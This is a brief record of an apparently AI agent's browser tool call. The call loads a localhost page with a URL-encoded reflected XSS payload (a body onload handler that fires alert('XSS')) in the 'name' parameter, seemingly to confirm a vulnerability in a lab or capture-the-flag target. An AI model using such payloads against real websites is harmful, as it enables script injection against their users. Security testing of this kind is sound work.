# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, navigate with setTimeout alert so page loads first then dialog fires","directly_call_identifier":"browser_settimeout_alert_nonblock","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"xss-verify","timeout":20,"url":"http://127.0.0.1:32824/page?name=%3Cbody%20onload%3DsetTimeout(function%28%29%7Balert%28%27XSS%27%29%7D%2C100)%3E"}}
```

